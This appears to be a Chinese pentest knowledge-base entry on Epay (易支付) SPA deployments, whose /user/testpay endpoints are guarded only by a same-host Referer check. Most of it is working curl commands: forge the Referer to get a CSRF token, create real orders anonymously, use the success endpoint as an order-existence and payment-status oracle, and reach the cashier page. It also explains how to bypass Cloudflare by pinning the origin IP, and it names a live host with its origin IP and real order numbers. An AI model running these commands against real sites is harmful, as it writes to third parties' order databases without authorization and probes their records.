# 易支付新版 SPA 部署：/user/testpay/* 只挂「同域 Referer」门 → 零 Cookie 匿名建单 + 订单 oracle

## 0. 一句话

同站 `/user/<module>/<action>` 正常由会话门拦住，但**遗留的 testpay 控制器**（`init` / `submit` / `success`）在新版 SPA 部署上
只挂了一道 `parse_url($_SERVER['HTTP_REFERER'])['host'] === $_SERVER['HTTP_HOST']` 的字符串比对门：

- 不带 Referer → **HTTP 403 / 9B `Forbidden`**（后端 PHP 返回，同时下发 `PHPSESSID`）
- 只补一枚同域 `Referer` → **200 业务 JSON**

⇒ 该门等价于不存在。零账号 / 零 Cookie / 零口令可完成：领 `csrf_token` → 以 0.01 元建**真实写库**订单 →
用 `success` 两档文案做订单存在性/支付状态 oracle → 该单零 Cookie 直达 `/payment/submit` 收银链路。

## 1. 前置条件与架构判定

- 目标为易支付系 **新版 SPA 部署**：`GET /user/` → 200 / ~1519B，`<div id="app"></div>` + `/static/assets/index-<hash>.js`。
- 业务层存活对照：`GET /api.php` → 200 / 27B `{"code":-5,"msg":"No Act!"}`。
- 老模板整族（`/getshop.php` `/gold.php` `/cashier.php` `/install/` `/paypage/*.php` `/cron.php`）**一律不存在**，
  落同一张 2020B 自定义页（`<title>404 - 页面不存在</title>`）——不要据此判「目标无漏洞」。
- 零账号 / 零 Cookie / 零口令 / 零签名；唯一需要的「凭据」是可任意伪造的 Referer 头。
- 通道铁律：`curl -sk --noproxy '*'` 直连源站；Cloudflare/前置存在时加 `--resolve <host>:443:<源站IP>` 钉源站。
  走平台 mitm 代理会 TLS EOF / CONNECT 502 / 改写响应体 → 全阴性假结论。
- 桌面 Chrome UA；串行间隔 ≥3s。建单属**写操作**：只用 0.01 元、单号自建，禁止区间枚举、禁止批量建单。

## 2. 复现（4 发闭环）

### 2.1 门控差分 —— 唯一变量 = Referer

```bash
H='https://<epay-spa-host>'
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'

# 负控：不带 Referer
curl -sk --noproxy '*' -m 25 -A "$UA" -w '\n[%{http_code} %{size_download}B]\n' \
  "$H/user/testpay/init"
# → HTTP 403 / 9B  Forbidden
#   Set-Cookie: PHPSESSID=<REDACTED>   （后端 PHP 返回 JSON/文本并下发会话，说明门写在业务代码里）

# 决定性一发：只加同域 Referer
curl -sk --noproxy '*' -m 25 -A "$UA" \
  -H 'X-Requested-With: XMLHttpRequest' \
  -H "Referer: $H/user/testpay" \
  -c ck.txt "$H/user/testpay/init"
# → HTTP 200 / 272B
# {"code":200,"msg":"ok","data":{"csrf_token":"<REDACTED>","trade_no":"<占位19位>","money":1,
#   "paytype":[{"id":1,"name":"alipay"},{"id":2,"name":"wxpay"}],"captcha_open":0,"sitename":"..."}}
```

**判据**：403→200 的翻转只由这一个头决定；`Origin`、`X-Requested-With`、会话都不参与。
`init` 返回的 `trade_no` 只是**占位号**，不是真实订单。

### 2.2 匿名建单 —— 登录门与 CSRF 门双双未生效

```bash
# 必须同一 cookie jar 内现取 csrf_token（token 与会话/时效绑定，重放旧 token 会失败）
curl -sk --noproxy '*' -m 25 -A "$UA" \
  -H "Referer: $H/user/testpay" -b ck.txt -c ck.txt \
  --data "money=0.01&typeid=1&csrf_token=<32hex>" \
  "$H/user/testpay/submit"
# → HTTP 200 / 96B
# {"code":200,"msg":"ok","data":{"url":"/payment/submit?typeid=1&trade_no=<新19位单号>"}}
```

**判据**：返回的单号与 `init` 占位号不同、由服务端现生成 ⇒ 订单**真实写入订单库**（不是内存假响应），
且本应拦在前面的登录中间件与 CSRF 校验都没有生效。

### 2.3 落库确认 + 零鉴权订单 oracle（两档文案可分叉）

```bash
curl -sk --noproxy '*' -A "$UA" -H "Referer: $H/user/testpay" \
  "$H/user/testpay/success?trade_no=<自建19位单号>"
# → 200 / 42B  {"code":400,"msg":"订单未完成支付"}

curl -sk --noproxy '*' -A "$UA" -H "Referer: $H/user/testpay" \
  "$H/user/testpay/success?trade_no=ZZTEST0001"
# → 200 / 39B  {"code":400,"msg":"订单号不存在"}
```

⇒ 自建单命中「存在且未支付」分支、伪单号命中「不存在」分支：既坐实真实落库，又构成
**零鉴权订单存在性 + 支付状态 oracle**（只做点值抽样，禁止区间枚举）。

### 2.4 匿名单直达收银链路

```bash
curl -sk --noproxy '*' -m 25 -A "$UA" -o pay.html -w '[%{http_code} %{size_download}B]\n' \
  "$H/payment/submit?typeid=1&trade_no=<自建19位单号>"
# → HTTP 200 / 3515B  <!doctype html>...<title>跳转中</title>...   （零 Cookie）
```

⇒ 匿名建出的订单可直接进入平台真实收银/下单链路。**到此停止**：不请求支付网关、不发起任何资金动作。

## 3. 判据矩阵（本族速查）

| 观测 | 含义 |
|---|---|
| `GET /user/testpay/init` 无 Referer → **403 / 9B `Forbidden`** | 命中「Referer 同域门」（本条） |
| `POST /user/testpay/submit` → 200 / **35B `{"code":401,"msg":"login required"}`** | 该实例挂的是会话门，非本条（换 kb#28586 打法） |
| `POST /user/testpay/submit` → 200 / **37B `{"code":400,"msg":"CSRF TOKEN ERROR"}`** | 已越过登录门，卡 action 内 CSRF（多半没带 token 或复用旧 token） |
| 带 Referer 的 `init` → 200 业务 JSON，含 `csrf_token` + `captcha_open=0` | 门已绕过，可继续建单 |
| `submit` → 200 / 96B 且 `trade_no` ≠ init 占位号 | 匿名建单成功（真实写库） |
| `success` → 42B「订单未完成支付」 / 39B「订单号不存在」 | 两档可分叉 = 订单存在性 + 支付状态 oracle |
| 任意路径 → 2020B `404 - 页面不存在` 且与随机路径逐字节相同 | 自定义兜底页；**不是**结论，需用 `/api.php` 200/27B 做业务层存活对照 |

## 4. 影响与边界

1. **匿名写订单库**：`submit` 的服务端校验只剩 `csrf_token`，而该 token 由同样零鉴权的 `init` 免费下发 ⇒ 等价于完全公开的建单接口。
2. **零鉴权订单 oracle**：`success` 用两档文案区分「存在未付 / 不存在」，可用于探测本平台订单库（点值抽样）。
3. **资金链路可达**：匿名订单零 Cookie 直接进入 `/payment/submit` 收银页；是否进一步到真实网关取决于站点通道配置，本条目只到「收银链接可达」为止。
4. **不虚报**：`success` 的命中分支只回状态文案，未观察到订单金额/商品等字段回显；建单金额限于 0.01 元点值取证 ⇒ 定 **high**（匿名写库 + 收银链路），不外推到「可读取全量订单字段」。

## 5. 常见失败原因 / 假阴性

1. **走了代理**：TLS EOF / 502 / 响应被改写 → 全部读成阴性。必须 `--noproxy '*'`，前置/CDN 时 `--resolve` 钉源站。
2. **只带 `X-Requested-With` / `Origin` 不带 Referer**：仍 403。判据是 `parse_url(Referer)['host'] === HTTP_HOST`，**同域任意路径均可**（`/user/`、`/user/testpay` 都行），异域 Referer 必 403（阴性对照必做）。
3. **拿 HTTP 状态码当唯一判据**：本族失败多为 `200 + {"code":4xx}`，但本条的 `init` 是 **真 403 + 9B 文本**；两套都要按 body 内容/长度判。
4. **csrf 复用**：`csrf_token` 与会话/时效绑定，必须同一 cookie jar 先 `init` 现取；否则回 37B `CSRF TOKEN ERROR`。
5. **用 init 的占位 `trade_no` 判订单存在性**：必然「订单号不存在」，真单号只能是 `submit` 返回的那个。
6. **在新版 SPA 上摸老模板路径**：`/getshop.php`、`/gold.php`、`/cashier.php`、`/paypage/*.php`、`/cron.php` 全落 2020B 兜底页，不是「目标无漏洞」，先判架构。
7. **把单接口错配写成全站裸奔**：`/user/auth/sysinfo` 等同族接口也常只挂 Referer 门（见 kb#28400），但 `account/userinfo`、`common/menuList` 等仍是真会话门（302 `Location: ./`），必须做边界对照。

## 6. 与既有条目的关系（首发怎么分流）

- **kb#28586（fe.i6ls.com，另一实例）**：同为 Epay 系 SPA 的 `/user/testpay`，但那边是**登录门整体缺失**——无 Referer 门，`submit` 直接回 `37B CSRF TOKEN ERROR`。
  本条的实例是**门存在、但只比 Referer host**，首发 `init` 回 `403 / 9B` 即分流。两者结论同向（匿名建单 + success oracle），机制不同，不要互相覆盖。
- **kb#28400（同一 host 的 /user/auth/sysinfo）**：该实例把「同域 Referer 门」当通用弱鉴权用在多处；本条是其在遗留 testpay 控制器上的延伸——同一弱点面导致 testpay 家族也裸奔。
- **kb#28505 / kb#28586（amount 侧）**：`testpay/submit` 的 `money` 无服务端校验（可任意/超长小数）在 fe.i6ls.com 已实测，本条不重复验证金额侧，只做 0.01 元点值。

## 7. 实例证据

`pay.clygen.com`（源站 209.236.112.246，Cloudflare 前置），2026-11-12，curl 8.x，全程 `--noproxy '*' --resolve` 直连源站，
零账号零 Cookie 零口令，串行 ≥3s，共 28 发（≤30 预算）：

- 无 Referer `init` → 403 / 9B `Forbidden` + `Set-Cookie: PHPSESSID=<REDACTED>`
- 同域 Referer `init` → 200 / 272B，`csrf_token=<REDACTED>`、占位 `trade_no=20261113011440600`、`money=1`、`paytype=[alipay,wxpay]`、`captcha_open=0`
- `submit(money=0.01&typeid=1)` → 200 / 96B，`url=/payment/submit?typeid=1&trade_no=2026111301144388456`（服务端生成的新 19 位单号）
- `success?trade_no=2026111301144388456` → 42B「订单未完成支付」；`success?trade_no=ZZTEST0001` → 39B「订单号不存在」
- 零 Cookie `GET /payment/submit?typeid=1&trade_no=2026111301144388456` → 200 / 3515B「跳转中」HTML（停止，未请求网关）
- 阴性对照：`/getshop.php`、`/install/`、`/gold.php`、`/cashier.php`、`/paypage/{success,index,ajax}.php`、`/cron.php` 全部 2020B 同页
  （与随机路径 `/zzz_notexist_9f8a7q.php` 逐字节相同，md5=8fe1101234f9a14f39707e58becc61fd）；`/api.php` → 200 / 27B `{"code":-5,"msg":"No Act!"}`；
  `/user/` → 200 / 1519B Vue3+Vite 壳 ⇒ 老模板整族在代码层不存在